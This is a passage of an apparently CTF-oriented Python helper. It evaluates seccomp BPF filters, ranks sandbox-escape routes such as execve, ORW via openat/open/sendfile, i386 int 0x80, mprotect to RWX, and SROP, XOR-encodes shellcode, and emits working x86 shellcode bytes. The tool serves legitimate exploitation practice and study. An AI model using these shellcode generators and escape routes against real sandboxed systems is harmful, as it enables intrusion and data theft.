#!/usr/bin/env python3
"""pwn-shellcode-seccomp-orw 辅助脚本 —— seccomp dump 解析/BPF 求值 / ORW 逃逸路线推荐 /
坏字节扫描 / XOR 编码器 / ORW shellcode 字节骨架（零第三方依赖）。

子命令：
  parse-seccomp  解析 `seccomp-tools dump` 文本或 raw sock_filter[]（二进制，8 字节/条），
                 用内置 BPF 解释器对 0..0x1ff 每个 syscall 真求值，输出 ALLOW/ERRNO/KILL 集合
  recommend      由 dump 或 --allow 列表给出逃逸路线（ORW / i386 int 0x80 / sendfile /
                 mprotect-JIT / execveat / retfq 可行性），并说明每条为什么通或不通
  sc-check       扫描 shellcode 十六进制/文件里的坏字节（默认 00/0a/0d），给偏移与处置建议
  encode         XOR 单字节编码：--find-key 暴力找"编码后无坏字节"的 key，输出编码体 +
                 解码 stub 字节（stub 会在本地真跑一遍验证）
  orw            生成 ORW shellcode：openat / open / sendfile / mprotect / compact，
                 --arch amd64|i386，输出 hex + 汇编清单，可选 --out 落文本
  selftest       纯内存断言：BPF 求值、动作分类、编码往返、orw 字节自洽

示例：
  python3 helper.py parse-seccomp --in dump.txt --json
  python3 helper.py recommend --in dump.txt
  python3 helper.py sc-check --hex 4831c0b001 --bad 00,0a --json
  python3 helper.py encode --hex 4831c0b001 --find-key --bad 00,0a --json
  python3 helper.py orw --arch amd64 --variant openat --path flag --out artifacts/orw.txt
"""
from __future__ import annotations

import argparse
import json
import os
import re
import struct
import sys

# ---------------------------------------------------------------- 动作码

SECCOMP_RET = {
    0x00000000: "KILL_THREAD",
    0x00010000: "KILL",              # 老内核别名，语义同 KILL_THREAD
    0x00030000: "TRAP",
    0x00050000: "ERRNO",
    0x7FC00000: "USER_NOTIF",
    0x7FF00000: "TRACE",
    0x7FFC0000: "LOG",
    0x7FFF0000: "ALLOW",
    0x80000000: "KILL_PROCESS",
}
RET_MASK = 0xFFFF0000
KILL_ACTIONS = ("KILL_THREAD", "KILL", "KILL_PROCESS")

AUDIT_ARCH_X86_64 = 0xC000003E
AUDIT_ARCH_I386 = 0x40000003
AUDIT_ARCH_AARCH64 = 0xC00000B7

# seccomp_data 里的字段偏移（内核 uapi/linux/seccomp.h）
OFF_NR, OFF_ARCH, OFF_IP, OFF_ARGS = 0, 4, 8, 16

# ------------------------------------------------ syscall 号 → 名字（常用子集，未知写 unknown(N)）
SYSCALL_X86_64 = {
    0: "read", 1: "write", 2: "open", 3: "close", 4: "stat", 5: "fstat", 6: "lstat",
    7: "poll", 8: "lseek", 9: "mmap", 10: "mprotect", 11: "munmap", 12: "brk",
    13: "rt_sigaction", 14: "rt_sigprocmask", 15: "rt_sigreturn", 16: "ioctl",
    17: "pread64", 18: "pwrite64", 19: "readv", 20: "writev", 21: "access", 22: "pipe",
    23: "select", 24: "sched_yield", 25: "mremap", 28: "madvise", 32: "dup", 33: "dup2",
    35: "nanosleep", 39: "getpid", 40: "sendfile", 41: "socket", 42: "connect",
    43: "accept", 44: "sendto", 45: "recvfrom", 46: "sendmsg", 47: "recvmsg",
    49: "bind", 50: "listen", 53: "socketpair", 56: "clone", 57: "fork", 58: "vfork",
    59: "execve", 60: "exit", 61: "wait4", 62: "kill", 63: "uname", 69: "msync",
    72: "fcntl", 73: "flock", 74: "fsync", 78: "getdents", 79: "getcwd", 80: "chdir",
    82: "rename", 83: "mkdir", 84: "rmdir", 87: "unlink", 89: "readlink",
    96: "gettimeofday", 97: "getrlimit", 102: "getuid", 104: "getgid", 105: "setuid",
    106: "setgid", 107: "geteuid", 108: "getegid", 110: "getppid", 131: "sigaltstack",
    137: "statfs", 155: "pivot_root", 157: "prctl", 158: "arch_prctl", 165: "mount",
    166: "umount2", 186: "gettid", 202: "futex", 217: "getdents64", 218: "set_tid_address",
    228: "clock_gettime", 230: "clock_nanosleep", 231: "exit_group", 257: "openat",
    258: "mkdirat", 262: "newfstatat", 263: "unlinkat", 267: "readlinkat",
    273: "set_robust_list", 288: "accept4", 292: "dup3", 293: "pipe2", 318: "getrandom",
    319: "memfd_create", 322: "execveat", 327: "preadv", 328: "pwritev", 332: "statx",
    334: "rseq", 435: "clone3", 437: "openat2",
}
SYSCALL_I386 = {
    1: "exit", 3: "read", 4: "write", 5: "open", 6: "close", 11: "execve",
    12: "chdir", 19: "lseek", 20: "getpid", 33: "access", 37: "kill", 38: "rename",
    39: "mkdir", 40: "rmdir", 41: "dup", 42: "pipe", 45: "brk", 54: "ioctl",
    63: "dup2", 85: "readlink", 90: "mmap", 91: "munmap", 92: "truncate",
    102: "socketcall", 106: "stat", 120: "clone", 122: "uname", 125: "mprotect",
    140: "_llseek", 141: "getdents", 145: "readv", 146: "writev",
    173: "rt_sigreturn", 174: "rt_sigaction", 175: "rt_sigprocmask",
    187: "sendfile", 192: "mmap2", 195: "stat64", 220: "getdents64",
    239: "sendfile64", 240: "fcntl64", 252: "exit_group", 295: "openat",
    322: "execveat", 358: "statx",
}
ARCH_NAMES = {
    AUDIT_ARCH_X86_64: "ARCH_X86_64", AUDIT_ARCH_I386: "ARCH_I386",
    AUDIT_ARCH_AARCH64: "ARCH_AARCH64", 0x40000028: "ARCH_ARM",
    0xC00000F3: "ARCH_RISCV64", 0x00000008: "ARCH_MIPS",
}


class HelperError(Exception):
    """带中文 message 的失败；CLI 层统一转 rc=2。"""


def load_binary(path):
    if path is None or path == "":
        raise HelperError("缺少文件路径")
    if not os.path.exists(path):
        raise HelperError("文件不存在: %s" % path)
    if os.path.isdir(path):
        raise HelperError("这是目录不是文件: %s" % path)
    try:
        with open(path, "rb") as fh:
            return fh.read()
    except OSError as exc:
        raise HelperError("读取失败: %s (%s)" % (path, exc))


def hx(value):
    return "0x%x" % (value & 0xFFFFFFFFFFFFFFFF)


def syscall_name(nr, arch_bits=64):
    table = SYSCALL_I386 if arch_bits == 32 else SYSCALL_X86_64
    return table.get(nr, "unknown(%d)" % nr)


def action_of(ret):
    """把 SECCOMP_RET 原始值拆成 (动作名, data)。未知动作写 unknown_ret(0x..)。"""
    act = ret & RET_MASK
    data = ret & 0xFFFF
    if act == 0x00010000:
        return "KILL", data
    name = SECCOMP_RET.get(act)
    if name is None:
        if act == 0:
            return "KILL_THREAD", data
        return "unknown_ret(0x%08x)" % act, data
    return name, data


# ---------------------------------------------------------------- dump 解析

DUMP_LINE = re.compile(
    r"^\s*(\d+):\s+(0x[0-9a-fA-F]{2})\s+(0x[0-9a-fA-F]{2})\s+(0x[0-9a-fA-F]{2})"
    r"\s+(0x[0-9a-fA-F]{4,16})\s*(.*)$")


def parse_dump_text(text):
    """解析 seccomp-tools 文本：raw 四字段是真源，后面的可读注释只做展示。"""
    insns = []
    arch_values = []
    for line in text.splitlines():
        m = DUMP_LINE.match(line)
        if not m:
            continue
        code = int(m.group(2), 16)
        jt = int(m.group(3), 16)
        jf = int(m.group(4), 16)
        k = int(m.group(5), 16)
        insns.append({"idx": int(m.group(1)), "code": code, "jt": jt, "jf": jf, "k": k,
                      "text": (m.group(6) or "").strip()})
        # arch 校验的判据：拿 arch 字段（LD W ABS 4）去比常量，常量本身出现在比较指令的 k 里。
        # 只认 k∈ARCH_NAMES 的跳转指令；只看 LD 的 k 会读到偏移 4，那不是 arch 值。
        if (code & 0x07) == 0x05 and k in ARCH_NAMES:
            arch_values.append(k)
    return insns, arch_values


def parse_raw_bpf(data):
    """raw sock_filter[]：u16 code / u8 jt / u8 jf / u32 k，小端，8 字节一条。"""
    if len(data) % 8 != 0:
        raise HelperError("raw BPF 长度 %d 不是 8 的倍数（struct sock_filter 是 8 字节）"
                          % len(data))
    insns = []
    for i in range(len(data) // 8):
        code, jt, jf, k = struct.unpack("<HBBI", data[i * 8:i * 8 + 8])
        insns.append({"idx": i, "code": code, "jt": jt, "jf": jf, "k": k,
                      "text": "raw"})
    return insns


def load_dump(path=None, raw=False):
    if path:
        data = load_binary(path)
        text = data.decode("utf-8", errors="replace")
        if not raw and ("line  CODE" in text or DUMP_LINE.search(text)):
            insns, arch_values = parse_dump_text(text)
            if not insns:
                raise HelperError("文件里没解析到 dump 行（先确认是 seccomp-tools dump 的输出）")
            return insns, arch_values, "text", text
        return parse_raw_bpf(data), [], "raw", ""
    text = sys.stdin.read()
    if not text.strip():
        raise HelperError("stdin 没有内容：用 --in dump.txt 或把 dump 管道进来")
    insns, arch_values = parse_dump_text(text)
    if not insns:
        raise HelperError("stdin 里没有 dump 行")
    return insns, arch_values, "text", text


# ---------------------------------------------------------------- BPF 解释器

def bpf_load(data_words, offset, size):
    """按 ld [k] 的宽度取 seccomp_data 的字。越界按 0 处理（真内核会直接拒装）。"""
    if offset % 4 and size == 4:
        return 0
    idx = offset // 4
    if idx < 0 or idx >= len(data_words):
        return 0
    word = data_words[idx]
    if size == 1:
        return (word >> (8 * (offset % 4))) & 0xFF
    if size == 2:
        return (word >> (8 * (offset % 4))) & 0xFFFF
    return word


def bpf_eval(insns, syscall_nr, arch=AUDIT_ARCH_X86_64, ip=0x401000, args=None,
             max_steps=4096):
    """真跑一遍过滤器的 BPF 解释器；返回命中指令的 RET 原始值。

    支持 seccomp 实际会出现的子集：LD/LDX（IMM/ABS/MEM/LEN）、ST/STX、ALU（K/X）、
    JMP（JA/JEQ/JGT/JGE/JSET）、RET、MISC（TAX/TXA）。遇到不支持的类 → HelperError(rc=3)。
    """
    if args is None:
        args = [0, 0, 0, 0, 0, 0]
    words = [syscall_nr, arch, ip & 0xFFFFFFFF, (ip >> 32) & 0xFFFFFFFF,
             args[0] & 0xFFFFFFFF, (args[0] >> 32) & 0xFFFFFFFF,
             args[1] & 0xFFFFFFFF, (args[1] >> 32) & 0xFFFFFFFF,
             args[2] & 0xFFFFFFFF, (args[2] >> 32) & 0xFFFFFFFF,
             args[3] & 0xFFFFFFFF, (args[3] >> 32) & 0xFFFFFFFF,
             args[4] & 0xFFFFFFFF, (args[4] >> 32) & 0xFFFFFFFF,
             args[5] & 0xFFFFFFFF, (args[5] >> 32) & 0xFFFFFFFF]
    A = 0
    X = 0
    mem = {}
    pc = 0
    steps = 0
    while 0 <= pc < len(insns):
        steps += 1
        if steps > max_steps:
            raise HelperError("BPF 求值超过 %d 步：过滤器可能有环（真内核会拒绝装载）"
                              % max_steps)
        ins = insns[pc]
        code, jt, jf, k = ins["code"], ins["jt"], ins["jf"], ins["k"]
        cls = code & 0x07
        if cls == 0x00:                                  # LD
            size = code & 0x18
            mode = code & 0xE0
            if mode == 0x00:
                A = k
            elif mode == 0x20:
                A = bpf_load(words, k, 1 if size == 0x10 else 2 if size == 0x08 else 4)
            elif mode == 0x60:
                A = mem.get(k, 0)
            elif mode == 0x80:
                A = len(words) * 4
            else:
                raise HelperError("不支持的 LD 模式 0x%02x（第 %d 条）" % (mode, pc))
            pc += 1
        elif cls == 0x01:                                # LDX
            mode = code & 0xE0
            if mode == 0x60:
                X = mem.get(k, 0)
            elif mode == 0x00:
                X = k
            elif mode == 0x80:
                X = len(words) * 4
            else:
                raise HelperError("不支持的 LDX 模式 0x%02x（第 %d 条）" % (mode, pc))
            pc += 1
        elif cls == 0x02:                                # ST
            mem[k] = A
            pc += 1
        elif cls == 0x03:                                # STX
            mem[k] = X
            pc += 1
        elif cls == 0x04:                                # ALU
            op = code & 0xF0
            src = code & 0x08
            v = X if src else k
            if op == 0x00:
                A = (A + v) & 0xFFFFFFFF
            elif op == 0x10:
                A = (A - v) & 0xFFFFFFFF
            elif op == 0x20:
                A = (A * v) & 0xFFFFFFFF
            elif op == 0x30:
                A = 0 if v == 0 else (A // v) & 0xFFFFFFFF
            elif op == 0x40:
                A = (A | v) & 0xFFFFFFFF
            elif op == 0x50:
                A = (A & v) & 0xFFFFFFFF
            elif op == 0x60:
                A = (A << (v & 31)) & 0xFFFFFFFF
            elif op == 0x70:
                A = (A >> (v & 31)) & 0xFFFFFFFF
            elif op == 0x80:
                A = (-A) & 0xFFFFFFFF
            elif op == 0x90:
                A = (A % v) & 0xFFFFFFFF if v else 0
            elif op == 0xA0:
                A = (A ^ v) & 0xFFFFFFFF
            else:
                raise HelperError("不支持的 ALU 操作 0x%02x（第 %d 条）" % (op, pc))
            pc += 1
        elif cls == 0x05:                                # JMP
            op = code & 0xF0
            if op == 0x00:
                pc += k + 1
            elif op == 0x10:
                pc += (jt if A == k else jf) + 1
            elif op == 0x20:
                pc += (jt if A > k else jf) + 1
            elif op == 0x30:
                pc += (jt if A >= k else jf) + 1
            elif op == 0x40:
                pc += (jt if (A & k) else jf) + 1
            elif op == 0x50:
                pc += (jt if A != k else jf) + 1
            else:
                raise HelperError("不支持的 JMP 操作 0x%02x（第 %d 条）" % (op, pc))
        elif cls == 0x06:                                # RET
            if code & 0x18:
                return A & 0xFFFFFFFF, pc
            return k & 0xFFFFFFFF, pc
        elif cls == 0x07:                                # MISC
            op = code & 0xF0
            if op == 0x00:
                X = A
            elif op == 0x80:
                A = X
            else:
                raise HelperError("不支持的 MISC 操作 0x%02x（第 %d 条）" % (op, pc))
            pc += 1
        else:
            raise HelperError("不支持的 BPF 类 0x%02x（第 %d 条）" % (cls, pc))
    raise HelperError("BPF 落到末尾没有 RET：过滤器不合法")


def analyze(insns, arch_values, nr_max=0x200, probe_i386=True):
    """对 0..nr_max 每个 syscall 真求值；顺带用 ARCH_I386 探一遍看 32 位路线是否也放行。"""
    arch_check = len(arch_values) > 0
    main_arch = arch_values[0] if arch_values else AUDIT_ARCH_X86_64
    bits = 32 if main_arch == AUDIT_ARCH_I386 else 64
    allowed, killed, errno, other = [], [], [], []
    for nr in range(0, nr_max):
        ret, _ = bpf_eval(insns, nr, main_arch)
        name, data = action_of(ret)
        row = {"nr": nr, "name": syscall_name(nr, bits), "action": name,
               "ret": hx(ret)}
        if name == "ALLOW":
            allowed.append(row)
        elif name in KILL_ACTIONS:
            killed.append(row)
        elif name == "ERRNO":
            row["errno"] = data
            errno.append(row)
        else:
            row["data"] = data
            other.append(row)
    res = {
        "instructions": len(insns),
        "arch_values": [hx(a) for a in arch_values],
        "arch_names": [ARCH_NAMES.get(a, "unknown") for a in arch_values],
        "arch_check": arch_check,
        "arch_used": hx(main_arch),
        "bits": bits,
        "allowed": allowed,
        "killed": killed,
        "errno": errno,
        "other": other,
        "allowed_names": [r["name"] for r in allowed],
        "killed_names": [r["name"] for r in killed],
        "verdict": "",
    }
    if probe_i386:
        i386_allowed = []
        for nr in (1, 3, 4, 5, 11, 125, 187, 252, 295, 322):
            ret, _ = bpf_eval(insns, nr, AUDIT_ARCH_I386)
            name, data = action_of(ret)
            i386_allowed.append({"nr": nr, "name": syscall_name(nr, 32),
                                 "action": name, "ret": hx(ret)})
        res["i386_probe"] = i386_allowed
        res["i386_open_allowed"] = any(r["nr"] == 5 and r["action"] == "ALLOW"
                                       for r in i386_allowed)
    res["has"] = {
        "execve": _has(res, "execve"),
        "execveat": _has(res, "execveat"),
        "open": _has(res, "open"),
        "openat": _has(res, "openat"),
        "read": _has(res, "read"),
        "write": _has(res, "write"),
        "sendfile": _has(res, "sendfile"),
        "mmap": _has(res, "mmap") or _has(res, "mmap2"),
        "mprotect": _has(res, "mprotect"),
        "rt_sigreturn": _has(res, "rt_sigreturn"),
    }
    res["verdict"] = judge_verdict(res)
    return res


def _has(res, name):
    return any(r["name"] == name for r in res["allowed"])


def judge_verdict(res):
    """一句话结论：能不能直接 shell、要不要 ORW、还是根本没路。"""
    if res["has"]["execve"]:
        return "execve 放行：直接 execve('/bin/sh') 就能拿 shell，不需要 ORW"
    has = res["has"]
    if has["openat"] and has["read"] and has["write"]:
        return "openat+read+write 放行：走 ORW，读 flag 输出，别碰 execve"
    if has["open"] and has["read"] and has["write"]:
        return "open+read+write 放行（无 openat）：amd64 仍可用 open(2)，或走 i386 int 0x80"
    if has["sendfile"] and (has["open"] or has["openat"]):
        return "sendfile 放行：open(sendfile) 直接用，比 read+write 少一次拷贝"
    return "没有可用的读文件 syscall：要么换原语（ROP 直接 mmap/mprotect），要么这题不通"


# ---------------------------------------------------------------- 逃逸路线

def recommend(res=None, allow=None):
    """由 dump 结果或人工 --allow 列表给出路线；每条都写清"为什么通/为什么不通"。"""
    if allow is not None:
        names = [n.strip() for n in allow if n and n.strip()]
        res = {
            "arch_check": False, "allowed_names": names,
            "has": {k: (k in names) for k in
                    ("execve", "execveat", "open", "openat", "read", "write",
                     "sendfile", "mmap", "mprotect", "rt_sigreturn")},
            "source": "user",
        }
    if res is None:
        raise HelperError("recommend 需要 --in dump 或 --allow 列表")
    has = res["has"]
    arch_check = bool(res.get("arch_check"))
    routes = []

    def add(kind, ok, why, sc=None):
        routes.append({"route": kind, "feasible": bool(ok), "why": why,
                       "shellcode": sc})

    if has["execve"]:
        add("direct-execve", True, "execve 在 ALLOW 集合里：execve('/bin/sh',0,0) 直接拿 shell",
            "orw --variant execve")
    else:
        act = _action_of_name(res, "execve")
        add("direct-execve", False,
            "execve 的动作是 %s：%s" % (act or "未出现（默认 KILL）",
                                       "ERRNO 只会让它返回 -1，程序继续跑，但拿不到 shell，"
                                       "绝不能当成'允许'" if act == "ERRNO" else
                                       "调用即被杀/失败，必须换 ORW"))

    if has["execveat"]:
        add("execveat", True,
            "execveat 放行：execveat(AT_FDCWD, '/bin/sh', 0, 0, 0) 等同 execve，"
            "很多题目漏封这条", "orw --variant execveat")
    elif has["openat"] and has["read"] and has["write"]:
        add("orw-openat", True,
            "openat+read+write 全放行：openat(AT_FDCWD,'flag',0) → read → write(1,...)，"
            "全程只用白名单 syscall，不碰 arch 校验", "orw --variant openat")
    if has["open"] and has["read"] and has["write"]:
        add("orw-open", True,
            "open(2) 放行（x86-64 上 open=2 仍在）：amd64 直接 open，长度比 openat 短 3 字节",
            "orw --variant open")
    if has["open"] or res.get("i386_open_allowed"):
        add("orw-i386", (not arch_check),
            "只有 open 没 openat 时，i386 的 int 0x80 里 open=5、read=3、write=4；"
            + ("但 dump 里有 arch 校验 → retfq 切 32 位后 arch=ARCH_I386，"
               "会被第一条 JEQ 直接 KILL_PROCESS，这条路是死的" if arch_check else
               "dump 里无 arch 校验 → retfq 可用（需要 0x23/0x33 段选择子与 64 位段描述符）"),
            "orw --arch i386 --variant open")
    if has["sendfile"] and (has["open"] or has["openat"]):
        add("sendfile", True,
            "sendfile 放行且能 open：sendfile(1, fd, NULL, 0x100) 一次调用把文件搬到 stdout，"
            "shellcode 更短", "orw --variant sendfile")
    if has["mprotect"] and has["read"]:
        add("mprotect-jit", True,
            "mprotect+read 放行：NX 页也好办 —— mprotect(page,0x1000,7) 后再 read 第二段，"
            "典型 JIT/VM 题路线（要求手上有一个可写指针与页对齐地址）",
            "orw --variant mprotect")
    if not has["read"] and not has["mmap"] and not has["open"] and not has["openat"]:
        add("none", False,
            "既不能读文件也不能映射内存：过滤器把数据面全掐了；只能靠已经打开的 fd"
            "（比如 stdin 就是 flag）或绕过 seccomp（signal handler / SROP）")
    if has["rt_sigreturn"] and not has["execve"]:
        add("srop", True,
            "rt_sigreturn 放行：SROP 能把寄存器整块设好，再用白名单里的 read/write 走 ORW，"
            "省掉一串 gadget")
    ok = [r for r in routes if r["feasible"]]
    return {
        "source": res.get("source", "dump"),
        "arch_check": arch_check,
        "allowed_names": res["allowed_names"],
        "routes": routes,
        "best": ok[0]["route"] if ok else "none",
        "note": ("retfq 只有在**没有 arch 校验**时才可能通；有校验时内核拿 AUDIT_ARCH_I386"
                 "去比 0xC000003E，第一条 JEQ 就把它送进 KILL_PROCESS。"
                 "同理，只在 ALLOW 里出现的 x86-64 syscall 号，切到 32 位后语义全变。"),
    }


def _action_of_name(res, name):
    for group in ("allowed", "errno", "killed", "other"):
        for row in res.get(group, []):
            if row["name"] == name:
                return row["action"]
    return None


# ---------------------------------------------------------------- 坏字节 / 编码

def scan_bad(data, bad=(0x00, 0x0A, 0x0D)):
    """坏字节扫描：给出每个命中偏移，并区分"能不能靠 XOR 消掉"。"""
    hits = []
    for i, b in enumerate(data):
        if b in bad:
            hits.append({"offset": i, "byte": b})
    return {
        "len": len(data),
        "bad": list(bad),
        "hits": hits,
        "hit_count": len(hits),
        "bytes_hit": sorted({h["byte"] for h in hits}),
        "printable_ratio": round(sum(1 for b in data if 32 <= b < 127) / float(len(data)), 3)
        if data else 0.0,
        "alnum_ratio": round(sum(1 for b in data if chr(b).isalnum()) / float(len(data)), 3)
        if data else 0.0,
    }


def xor_encode(data, key):
    return bytes(b ^ (key & 0xFF) for b in data)


def find_key(data, bad=(0x00, 0x0A, 0x0D), key_is_injected=True):
    """暴力找"编码后不含坏字节"的 key；key 本身要出现在 stub 里，所以也要过坏字节表。"""
    tried = []
    for key in range(1, 256):
        if key_is_injected and key in bad:
            continue
        enc = xor_encode(data, key)
        hits = [b for b in enc if b in bad]
        tried.append({"key": key, "bad_hits": len(hits)})
        if not hits:
            return {"key": key, "encoded": enc, "tried": len(tried)}
    return {"key": None, "encoded": None, "tried": len(tried)}


# ---------------------------------------------------------------- ORW shellcode 骨架

def _pad_rel32(target_offset, insn_end):
    return (target_offset - insn_end) & 0xFFFFFFFF


def _rel32_bytes(target_offset, insn_end):
    return struct.pack("<I", _pad_rel32(target_offset, insn_end))


def build_orw(variant="openat", arch="amd64", path="flag", out_fd=1, buf_len=0x100):
    """手写指令字节（不装 keystone）：每条都带汇编原文，长度与 rel32 现算。

    amd64 走 openat(257)/open(2)/sendfile(40)/mprotect(10)；i386 走 int 0x80 的 5/3/4。
    path 尾巴补 NUL，字符串放在代码末尾，lea 的 rel32 由布局算出。
    """
    path_bytes = path.encode() + b"\x00"
    if arch == "i386" and variant in ("openat", "open"):
        variant = "open-i386"
    if arch == "amd64" and variant == "open-i386":
        variant = "open"
    asm = []
    code = bytearray()

    def emit(text, blob_hex):
        blob = bytes.fromhex(blob_hex.replace(" ", ""))
        asm.append({"asm": text, "bytes": blob.hex(), "offset": len(code)})
        code.extend(blob)
        return len(code)

    if variant in ("openat", "open"):
        # rsi = path（lea 的 rel32 稍后回填）
        lea_off = len(code)
        emit("lea rsi, [rip+path]", "48 8d 35 00000000")
        if variant == "openat":
            emit("mov rax, 257            ; __NR_openat", "48 c7 c0 01 01 00 00")
            emit("mov rdi, -100           ; AT_FDCWD", "48 c7 c7 9c ff ff ff")
            emit("xor r10d, r10d          ; mode=0", "45 31 d2")
        else:
            emit("mov rax, 2              ; __NR_open", "48 c7 c0 02 00 00 00")
            emit("mov rdi, rsi            ; path", "48 89 f7")
        emit("xor edx, edx            ; O_RDONLY", "31 d2")
        emit("syscall                 ; rax = fd", "0f 05")
        emit("mov rdi, rax            ; fd", "48 89 c7")
        emit("mov rsi, rsp            ; buf", "48 89 e6")
        emit("mov rdx, 0x%x         ; len" % buf_len,
             "48 c7 c2" + struct.pack("<I", buf_len).hex())
        emit("xor eax, eax            ; __NR_read", "31 c0")
        emit("syscall                 ; rax = n", "0f 05")
        emit("mov rdx, rax            ; n", "48 89 c2")
        emit("mov rsi, rsp            ; buf", "48 89 e6")
        emit("mov rdi, %d            ; stdout" % out_fd,
             "48 c7 c7" + struct.pack("<I", out_fd).hex())
        emit("mov rax, 1              ; __NR_write", "48 c7 c0 01 00 00 00")
        emit("syscall                 ; write(1, buf, n)", "0f 05")
        emit("mov rax, 60             ; __NR_exit", "48 c7 c0 3c 00 00 00")
        emit("xor edi, edi            ; status=0", "31 ff")
        emit("syscall", "0f 05")
        path_off = len(code)
        code.extend(path_bytes)
        asm.append({"asm": 'path: "%s"' % path, "bytes": path_bytes.hex(),
                    "offset": path_off})
        code[lea_off + 3:lea_off + 7] = _rel32_bytes(path_off, lea_off + 7)
    elif variant == "sendfile":
        lea_off = len(code)
        emit("lea rsi, [rip+path]", "48 8d 35 00000000")
        emit("mov rax, 2              ; __NR_open", "48 c7 c0 02 00 00 00")
        emit("mov rdi, rsi            ; path", "48 89 f7")
        emit("xor esi, esi            ; O_RDONLY", "31 f6")
        emit("xor edx, edx", "31 d2")
        emit("syscall                 ; rax = fd", "0f 05")
        emit("mov rsi, rax            ; in_fd", "48 89 c6")
        emit("mov rdi, %d             ; out_fd" % out_fd,
             "48 c7 c7" + struct.pack("<I", out_fd).hex())
        emit("xor edx, edx            ; offset=NULL", "31 d2")
        emit("mov r10, 0x%x          ; count" % buf_len,
             "49 c7 c2" + struct.pack("<I", buf_len).hex())
        emit("mov rax, 40             ; __NR_sendfile", "48 c7 c0 28 00 00 00")
        emit("syscall", "0f 05")
        emit("mov rax, 60", "48 c7 c0 3c 00 00 00")
        emit("xor edi, edi", "31 ff")
        emit("syscall", "0f 05")
        path_off = len(code)
        code.extend(path_bytes)
        asm.append({"asm": 'path: "%s"' % path, "bytes": path_bytes.hex(),
                    "offset": path_off})
        code[lea_off + 3:lea_off + 7] = _rel32_bytes(path_off, lea_off + 7)
    elif variant == "mprotect":
        emit("push rsp", "54")
        emit("pop rdi                 ; rdi = rsp", "5f")
        emit("and rdi, 0xfffffffffffff000 ; 页对齐", "48 81 e7 00 f0 ff ff")
        emit("mov rax, 10             ; __NR_mprotect", "48 c7 c0 0a 00 00 00")
        emit("mov rsi, 0x1000         ; len", "48 c7 c6 00 10 00 00")
        emit("mov rdx, 7              ; RWX", "48 c7 c2 07 00 00 00")
        emit("syscall", "0f 05")
        emit("jmp rdi                 ; 跳到刚变成可执行的栈页", "ff e7")
    elif variant == "open-i386":
        emit("xor eax, eax", "31 c0")
        emit("push eax                ; 字符串截断符", "50")
        emit("push 0x%s               ; \"%s\"" % (
            path.encode()[:4].ljust(4, b"\x00")[::-1].hex(), path),
             "68 " + path.encode()[:4].ljust(4, b"\x00").hex())
        emit("mov ebx, esp            ; path", "89 e3")
        emit("mov al, 5               ; __NR_open (i386)", "b0 05")
        emit("xor ecx, ecx            ; O_RDONLY", "31 c9")
        emit("xor edx, edx", "31 d2")
        emit("int 0x80", "cd 80")
        emit("mov ebx, eax            ; fd", "89 c3")
        emit("mov al, 3               ; __NR_read (i386)", "b0 03")
        emit("mov ecx, esp            ; buf", "89 e1")
        # 用 mov edx,imm32：mov dl,imm8 只能表达 ≤0xFF，0x100 会被截成 0 变成 read(..,0)
        emit("mov edx, 0x%x           ; len" % buf_len,
             "ba" + struct.pack("<I", buf_len).hex())
        emit("int 0x80", "cd 80")
        emit("mov edx, eax            ; n", "89 c2")
        emit("xor eax, eax", "31 c0")
        emit("mov al, 4               ; __NR_write (i386)", "b0 04")
        emit("mov edi, %d              ; stdout" % out_fd,
             "bf" + struct.pack("<I", out_fd).hex())
        emit("int 0x80", "cd 80")
        emit("mov al, 1               ; __NR_exit (i386)", "b0 01")
        emit("xor ebx, ebx", "31 db")
        emit("int 0x80", "cd 80")
    else:
        raise HelperError("不支持的 variant: %r（openat/open/sendfile/mprotect/open-i386）"
                          % variant)
    bad = scan_bad(bytes(code))
    return {
        "arch": arch, "variant": variant, "path": path, "len": len(code),
        "hex": bytes(code).hex(), "asm": asm,
        "bad": bad["hits"], "bad_count": bad["hit_count"],
        "note": ("含 \\x00 是因为 mov 立即数里必然有零字节；只喂 read() 的题不用管，"
                 "strcpy/过滤题要先跑 encode 把零字节消掉"),
    }


# ---------------------------------------------------------------- 渲染

def render_parse(r):
    print("instructions: %d   arch=%s(%s)  arch_check=%s  bits=%d"
          % (r["instructions"], ",".join(r["arch_names"]), ",".join(r["arch_values"]),
             r["arch_check"], r["bits"]))
    print("verdict     : %s" % r["verdict"])
    print("ALLOW (%d)  : %s" % (len(r["allowed"]),
                               " ".join("%s(%d)" % (x["name"], x["nr"])
                                        for x in r["allowed"])))
    errno_head = " ".join("%s(-%d)" % (x["name"], x["errno"]) for x in r["errno"][:14])
    print("ERRNO (%d)  : %s%s" % (len(r["errno"]), errno_head or "-",
                                  " ..." if len(r["errno"]) > 14 else ""))
    print("KILL  (%d)  : 前 16 条 %s" % (len(r["killed"]),
                                        " ".join("%s(%d)" % (x["name"], x["nr"])
                                                 for x in r["killed"][:16])))
    if r.get("i386_probe"):
        print("i386 probe  : %s" % " ".join("%s=%s" % (x["name"], x["action"])
                                            for x in r["i386_probe"]))
    print("has         : %s" % " ".join("%s=%s" % (k, "Y" if v else "-")
                                       for k, v in sorted(r["has"].items())))
    return 0


def render_recommend(r):
    print("source      : %s  arch_check=%s" % (r["source"], r["arch_check"]))
    print("allowed     : %s" % " ".join(r["allowed_names"]))
    print("best        : %s" % r["best"])
    for x in r["routes"]:
        print("  [%s] %-14s %s" % ("通" if x["feasible"] else "死", x["route"], x["why"]))
        if x.get("shellcode"):
            print("                 -> helper.py %s" % x["shellcode"].replace(" ", " ", 1))
    print("note        : %s" % r["note"])
    return 0


def render_bad(r, title="sc-check"):
    print("%s : len=%d hits=%d bytes=%s printable=%.3f alnum=%.3f"
          % (title, r["len"], r["hit_count"], [hex(b) for b in r["bytes_hit"]],
             r["printable_ratio"], r["alnum_ratio"]))
    for h in r["hits"][:24]:
        print("  hit 0x%02x @ %d" % (h["byte"], h["offset"]))
    if r["hit_count"] > 24:
        print("  ... 共 %d 处" % r["hit_count"])
    return 0


def render_encode(r):
    print("key    : %s   (试了 %d 个 key)" % (r["key"], r["tried"]))
    if r["key"] is None:
        print("[fail] 没有单字节 key 能消掉全部坏字节：改用双字节 XOR / 换指令编码")
        return 1
    print("encoded: %s" % r["encoded_hex"])
    print("stub   : %s" % r["stub_hex"])
    print("full   : %s  (%d bytes: stub %d + body %d)"
          % (r["full_hex"], r["full_len"], r["stub_len"], r["body_len"]))
    print("verify : %s" % r["verify"])
    print("stub-bad: %s" % (r["stub_bad"] or "无"))
    print("note   : %s" % r["note"])
    return 0


def render_orw(r):
    print("arch=%s variant=%s len=%d bytes" % (r["arch"], r["variant"], r["len"]))
    for a in r["asm"]:
        print("  %04x  %-44s  %s" % (a["offset"], a["bytes"], a["asm"]))
    print("hex  : %s" % r["hex"])
